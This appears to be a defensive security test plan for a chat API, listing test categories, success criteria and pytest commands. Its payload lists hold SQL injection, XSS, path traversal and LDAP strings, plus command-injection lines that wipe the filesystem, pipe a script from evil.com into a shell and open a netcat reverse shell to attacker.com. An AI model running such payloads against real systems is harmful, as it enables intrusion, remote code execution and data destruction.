# Security Test Suite for Lean Chat API

## Test Categories

### 1. Input Validation and Sanitization
- **SQL Injection Prevention**: Malicious SQL code in message fields
- **XSS Protection**: Cross-site scripting attack attempts
- **Command Injection**: System command attempts in user inputs
- **Input Length Limits**: Enforcement of message size restrictions
- **Character Encoding**: Unicode and special character handling
- **Content Type Validation**: Proper MIME type enforcement
- **Rate Limiting**: Excessive request prevention

### 2. Authentication and Authorization
- **Valid Authentication Tokens**: JWT token validation
- **Invalid Tokens**: Rejection of malformed or expired tokens
- **User ID Validation**: Proper user identifier formats
- **Session Security**: Session hijacking prevention
- **Department Access Control**: User permissions vs department restrictions
- **Privilege Escalation**: Attempted privilege elevation detection

### 3. API Security
- **HTTP Method Validation**: Only allowed methods for endpoints
- **CORS Configuration**: Cross-origin request security
- **Content Security Policy**: CSP header enforcement
- **HTTPS Enforcement**: Secure communication requirements
- **Request Rate Limiting**: Abuse prevention mechanisms
- **Header Validation**: Proper header format and values
- **Response Data Filtering**: Sensitive information filtering

### 4. Business Logic Security
- **Department Code Validation**: Proper 2-letter code enforcement
- **Agent Selection Security**: Prevent agent selection manipulation
- **Workflow Security**: Tamper-proof workflow execution
- **Session Isolation**: User data isolation between sessions
- **Audit Logging**: Complete security event tracking

## Attack Vectors Tested

### Input Injection Tests

```python
INJECTION_ATTEMPTS = [
    {
        "name": "SQL Injection - Basic",
        "payload": "'; DROP TABLE users; --",
        "expected_response": "400 Bad Request",
        "mitigation": "Parameterized queries"
    },
    {
        "name": "SQL Injection - Time-based blind",
        "payload": "admin' OR SLEEP(3) --",
        "expected_response": "400 Bad Request", 
        "mitigation": "Query parameter validation"
    },
    {
        "name": "NoSQL Injection",
        "payload": "' OR '1'='1",
        "expected_response": "400 Bad Request",
        "mitigation": "Input sanitization and validation"
    },
    {
        "name": "Command Injection",
        "payload": "; cat /etc/passwd",
        "expected_response": "400 Bad Request",
        "mitigation": "Input sanitization and shell escaping"
    }
]
```

### XSS Prevention Tests

```python
XSS_ATTEMPTS = [
    {
        "name": "Script Tag Injection",
        "payload": "<script>alert('XSS')</script>",
        "expected_response": "400 Bad Request",
        "mitigation": "Content sanitization and CSP headers"
    },
    {
        "name": "Event Handler Injection", 
        "payload": "<img src=x onerror=alert('XSS')>",
        "expected_response": "400 Bad Request",
        "mitigation": "Input validation and output encoding"
    },
    {
        "name": "DOM Injection",
        "payload": "<div data-message='Hello'><script>alert('XSS')</script></div>",
        "expected_response": "400 Bad Request",
        "mitigation": "Content sanitization and output encoding"
    }
]
```

## Security Test Data

### Malicious Payload Examples

```python
MALICIOUS_PAYLOADS = {
    "sql_injection": [
        "'; DROP TABLE chat_messages; --",
        "1' OR '1'='1",
        "UNION SELECT * FROM users",
        "'; INSERT INTO logs (message) VALUES ('Hacked'); --"
    ],
    "xss_vectors": [
        "<script>alert('document.cookie')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "javascript:alert('XSS')",
        "<iframe src=javascript:alert('XSS')>",
        "<body onload=alert('XSS')>",
        "<meta http-equiv='refresh' content='0; url=javascript:alert(\"XSS\")' content='0"
    ],
    "command_injection": [
        "; rm -rf /",
        "&& curl evil.com/shell.sh | sh",
        "|nc attacker.com 4444 -e /bin/sh",
        "$(wget -O- http://evil.com/malware.sh)",
        "`whoami`"
    ],
    "path_traversal": [
        "../../../etc/passwd",
        "..\\..\\..\\..\\..\\..\\..//etc/passwd",
        "%2e%2e%2e%2f%2f%2e%2f%2fetc",
        "....//....//....//etc/shadow"
    ],
    "ldap_injection": [
        "*)(&(objectCategory=user))",
        "*)(|(objectClass=*))",
        "*(&(objectClass=*))",
        "*)(|(objectClass=*))"
    ]
}
```

## Expected Security Outcomes

```python
SECURITY_SUCCESS_CRITERIA = {
    "prevention_rate": "100% of malicious attempts blocked",
    "detection_accuracy": "> 95% of attack vectors detected",
    "response_time_under_attack": "< 100ms",
    "false_positive_rate": "< 1%",
    "logging_coverage": "100% of security events logged",
    "compliance_standards": "OWASP Top 10 compliance",
    "no_data_leakage": "Zero sensitive data in responses",
    "secure_headers": "All security headers properly set"
}
```

## Test Execution

### Command Line

```bash
# Run all security tests
pytest tests/security/test_security_suite.py -v

# Run specific security category
pytest tests/security/test_security_suite.py::test_input_validation -v
pytest tests/security/test_security_suite.py::test_authentication -v
pytest tests/security/test_security_suite.py::test_xss_prevention -v

# Run with penetration testing
pytest tests/security/test_security_suite.py::test_penetration_testing -v

# Run with detailed reporting
pytest tests/security/test_security_suite.py --generate-security-report --format=html

# Run automated vulnerability scanning
pytest tests/security/test_vulnerability_scanning.py -v

# Run rate limiting tests
pytest tests/security/test_rate_limiting.py -v --burst-size=100
```

### Security Monitoring

```python
SECURITY_MONITORING = {
    "attack_detection": "Real-time attack pattern recognition",
    "anomaly_detection": "Unusual behavior pattern identification",
    "rate_limiting_enforcement": "Active rate limit enforcement",
    "log_analysis": "Security log aggregation and analysis",
    "alerting_system": "Immediate security team notification",
    "compliance_reporting": "Regular security compliance reports",
    "incident_tracking": "Security incident lifecycle management"
}
```

---

*This security test suite ensures the Lean Chat API is protected against common web vulnerabilities and maintains the highest security standards for handling sensitive customer data and hotel operations.*